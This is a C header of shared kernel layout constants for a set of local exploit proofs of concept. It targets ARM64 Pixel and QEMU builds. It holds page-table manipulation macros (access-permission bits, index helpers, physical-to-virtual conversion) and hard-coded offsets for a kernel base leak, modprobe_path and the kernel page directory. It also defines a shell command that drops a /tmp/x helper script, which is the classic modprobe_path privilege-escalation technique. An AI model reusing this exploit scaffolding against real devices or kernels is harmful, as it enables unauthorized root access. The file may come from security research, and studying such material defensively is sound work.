#ifndef ROGUARD_KERNEL_LAYOUT_H
#define ROGUARD_KERNEL_LAYOUT_H

#include <stdint.h>

/*
 * Centralized kernel layout constants for the local exploit PoCs.
 *
 * The shared/base values below track the current common exploit layout.
 * Other PoCs should derive their layout by adding/subtracting the deltas
 * defined later in this header.
 *
 * Build with -DROGUARD_LAYOUT_PIXEL for the Pixel layout.
 * Without it, the QEMU layout is used.
 */

#define PAGE_OFFSET   0xffffff8000000000ULL
#define PAGE_MASK     0x0000FFFFFFFFF000ULL

#define AP2_BIT       (1ULL << 6)   /* EL0 access: 0=allow, 1=deny */
#define AP1_BIT       (1ULL << 7)   /* Read-only:  0=RW,    1=RO   */

#define PGDIR_SHIFT   30            /* bits [38:30] */
#define PMD_SHIFT     21            /* bits [29:21] */
#define PTE_SHIFT     12            /* bits [20:12] */

#define PGD_INDEX(va) (((va) >> PGDIR_SHIFT) & 0x1FF)
#define PMD_INDEX(va) (((va) >> PMD_SHIFT) & 0x1FF)
#define PTE_INDEX(va) (((va) >> PTE_SHIFT) & 0x1FF)

static inline uint64_t roguard_pte_phys(uint64_t pte_val)
{
    return pte_val & PAGE_MASK;
}

static inline uint64_t roguard_phys_to_virt(uint64_t pa, uint64_t phys_offset)
{
    return PAGE_OFFSET + (pa - phys_offset);
}

static inline uint64_t roguard_pte_to_va(uint64_t pte_val, uint64_t phys_offset)
{
    return roguard_phys_to_virt(roguard_pte_phys(pte_val), phys_offset);
}

#ifdef ROGUARD_LAYOUT_PIXEL
#define ROGUARD_SHARED_LINEAR_BASE                  0xffffff8000010000ULL
#define ROGUARD_SHARED_PHYS_OFFSET                  0x0000000080000000ULL
#define ROGUARD_SHARED_UMH_INTERPRETER              "/system/bin/sh"
#else
#define ROGUARD_SHARED_LINEAR_BASE                  0xffffff8000210000ULL
#define ROGUARD_SHARED_PHYS_OFFSET                  0x0000000040000000ULL
#define ROGUARD_SHARED_UMH_INTERPRETER              "/bin/sh"
#endif

#define ROGUARD_SHARED_UMH_PATH                     "/tmp/x"
#define ROGUARD_SHARED_UMH_PATH_PADDED              ROGUARD_SHARED_UMH_PATH "\0\0"
#define ROGUARD_SHARED_UMH_SETUP_CMD \
    "echo '#!" ROGUARD_SHARED_UMH_INTERPRETER "\necho PWNED > /tmp/PWNED' > " \
    ROGUARD_SHARED_UMH_PATH

#define ROGUARD_SHARED_REGOFFSET_TABLE_OFFSET       0x01050640ULL
#define ROGUARD_SHARED_KBASE_LEAK_DELTA            0x01578a3aULL
#define ROGUARD_SHARED_MODPROBE_PATH_STATIC_OFFSET 0x01558b31ULL
#define ROGUARD_SHARED_MODPROBE_PATH_OFFSET        0x020b2598ULL
#define ROGUARD_SHARED_KPGD_BASE_OFFSET            0x01c58000ULL
#define ROGUARD_SHARED_MEMSTART_ADDR_OFFSET        0x016081a0ULL

#endif
